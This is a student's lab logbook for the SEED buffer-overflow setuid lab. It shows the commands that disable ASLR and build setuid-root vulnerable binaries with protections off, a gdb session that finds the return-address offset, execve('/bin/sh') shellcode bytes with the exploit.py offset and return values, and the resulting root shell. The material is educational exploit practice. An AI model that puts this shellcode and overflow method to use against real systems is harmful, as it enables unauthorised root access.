#Loogbook 5- Buffer Overfflow Attack Lab

##Lab set up
disable randoom address allocation for the start of the stack and heap using: sudo sysctl -w kernel.randomize_va_space=0
change sh to zsh: sudo ln -sf /bin/zsh /bin/sh


##Task 1
```bash
[10/15/25]seed@VM:~/.../shellcode$ make
gcc -m32 -z execstack -o a32.out call_shellcode.c
gcc -z execstack -o a64.out call_shellcode.c
[10/15/25]seed@VM:~/.../shellcode$ ./a32.out
$
[10/15/25]seed@VM:~/.../shellcode$ ./a64.out
$
```
Both shellcodes open an iteractive shell in the terminal.


##Task2

Altered L1 in makefile to 100+8*4
``` bash
[10/15/25]seed@VM:~/.../code$ make
gcc -DBUF_SIZE=160 -z execstack -fno-stack-protector -m32 -o stack-L2 stack.c
gcc -DBUF_SIZE=160 -z execstack -fno-stack-protector -m32 -g -o stack-L2-dbg stack.c
sudo chown root stack-L2 && sudo chmod 4755 stack-L2
gcc -DBUF_SIZE=200 -z execstack -fno-stack-protector -o stack-L3 stack.c
gcc -DBUF_SIZE=200 -z execstack -fno-stack-protector -g -o stack-L3-dbg stack.c
sudo chown root stack-L3 && sudo chmod 4755 stack-L3
gcc -DBUF_SIZE=10 -z execstack -fno-stack-protector -o stack-L4 stack.c
gcc -DBUF_SIZE=10 -z execstack -fno-stack-protector -g -o stack-L4-dbg stack.c
sudo chown root stack-L4 && sudo chmod 4755 stack-L4

$gdb stack-L1-dbg
GNU gdb (Ubuntu 9.2-0ubuntu1~20.04) 9.2
Copyright (C) 2020 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
<http://www.gnu.org/software/gdb/bugs/>.
Find the GDB manual and other documentation resources online at:
    <http://www.gnu.org/software/gdb/documentation/>.

For help, type "help".
Type "apropos word" to search for commands related to "word"...
/opt/gdbpeda/lib/shellcode.py:24: SyntaxWarning: "is" with a literal. Did you mean "=="?
  if sys.version_info.major is 3:
/opt/gdbpeda/lib/shellcode.py:379: SyntaxWarning: "is" with a literal. Did you mean "=="?
  if pyversion is 3:
Reading symbols from stack-L1-dbg...
gdb-peda$ b bof
Breakpoint 1 at 0x12ad: file stack.c, line 16.
gdb-peda$ run
Starting program: /home/seed/Documents/seed-labs/category-software/Buffer_Overflow_Setuid/Labsetup/code/stack-L1-dbg
Input size: 0
[----------------------------------registers-----------------------------------]
EAX: 0xffffca78 --> 0x0
EBX: 0x56558fb8 --> 0x3ec0
ECX: 0x60 ('`')
EDX: 0xffffce60 --> 0xf7fb4000 --> 0x1e6d6c
ESI: 0xf7fb4000 --> 0x1e6d6c
EDI: 0xf7fb4000 --> 0x1e6d6c
EBP: 0xffffce68 --> 0xffffd098 --> 0x0
ESP: 0xffffca5c --> 0x565563f4 (<dummy_function+62>:	add    esp,0x10)
EIP: 0x565562ad (<bof>:	endbr32)
EFLAGS: 0x292 (carry parity ADJUST zero SIGN trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
   0x565562a4 <frame_dummy+4>:	jmp    0x56556200 <register_tm_clones>
   0x565562a9 <__x86.get_pc_thunk.dx>:	mov    edx,DWORD PTR [esp]
   0x565562ac <__x86.get_pc_thunk.dx+3>:	ret
=> 0x565562ad <bof>:	endbr32
   0x565562b1 <bof+4>:	push   ebp
   0x565562b2 <bof+5>:	mov    ebp,esp
   0x565562b4 <bof+7>:	push   ebx
   0x565562b5 <bof+8>:	sub    esp,0x94
[------------------------------------stack-------------------------------------]
0000| 0xffffca5c --> 0x565563f4 (<dummy_function+62>:	add    esp,0x10)
0004| 0xffffca60 --> 0xffffce83 --> 0x456
0008| 0xffffca64 --> 0x0
0012| 0xffffca68 --> 0x3e8
0016| 0xffffca6c --> 0x565563c9 (<dummy_function+19>:	add    eax,0x2bef)
0020| 0xffffca70 --> 0x0
0024| 0xffffca74 --> 0x0
0028| 0xffffca78 --> 0x0
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value

Breakpoint 1, bof (str=0xffffce83 "V\004") at stack.c:16
16	{
gdb-peda$ next
[----------------------------------registers-----------------------------------]
EAX: 0x56558fb8 --> 0x3ec0
EBX: 0x56558fb8 --> 0x3ec0
ECX: 0x60 ('`')
EDX: 0xffffce60 --> 0xf7fb4000 --> 0x1e6d6c
ESI: 0xf7fb4000 --> 0x1e6d6c
EDI: 0xf7fb4000 --> 0x1e6d6c
EBP: 0xffffca58 --> 0xffffce68 --> 0xffffd098 --> 0x0
ESP: 0xffffc9c0 ("0pUV.pUVx\316\377\377")
EIP: 0x565562c5 (<bof+24>:	sub    esp,0x8)
EFLAGS: 0x206 (carry PARITY adjust zero sign trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
   0x565562b5 <bof+8>:	sub    esp,0x94
   0x565562bb <bof+14>:	call   0x565563fd <__x86.get_pc_thunk.ax>
   0x565562c0 <bof+19>:	add    eax,0x2cf8
=> 0x565562c5 <bof+24>:	sub    esp,0x8
   0x565562c8 <bof+27>:	push   DWORD PTR [ebp+0x8]
   0x565562cb <bof+30>:	lea    edx,[ebp-0x8c]
   0x565562d1 <bof+36>:	push   edx
   0x565562d2 <bof+37>:	mov    ebx,eax
[------------------------------------stack-------------------------------------]
0000| 0xffffc9c0 ("0pUV.pUVx\316\377\377")
0004| 0xffffc9c4 (".pUVx\316\377\377")
0008| 0xffffc9c8 --> 0xffffce78 --> 0x205
0012| 0xffffc9cc --> 0x0
0016| 0xffffc9d0 --> 0x0
0020| 0xffffc9d4 --> 0x0
0024| 0xffffc9d8 ("\"pUV\016")
0028| 0xffffc9dc --> 0xe
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value
20	    strcpy(buffer, str);
gdb-peda$ p $ebp
$1 = (void *) 0xffffca58
gdb-peda$ p &buffer
$2 = (char (*)[132]) 0xffffc9cc
gdb-peda$ p/d 0xffffca58 -0xffffc9cc
$3 = 140

```


##Task 3

Modify the values in the exploit.py:
shellcode= (
  "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
  "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
  "\xd2\x31\xc0\xb0\x0b\xcd\x80"
).encode('latin-1')



start = 517-len(shellcode) (place the shell in the beginning of the stack)
content[start:start + len(shellcode)] = shellcode

# Decide the return address value
# and put it somewhere in the payload
ret    =  0xffffca58 + 400
offset = 144

``` bash
[10/15/25]seed@VM:~/.../code$ ./exploit.py
[10/15/25]seed@VM:~/.../code$ ./stack-L1
Input size: 517
# whoami
root

```
We placed the shellcode in the begining of the stack of the process, and the rest we fill with NOPs the remaining addresses so it is easier to land in the shellcode address.
Once the program lands in the sheellcode address and since the program as root access it opens up a root shell.




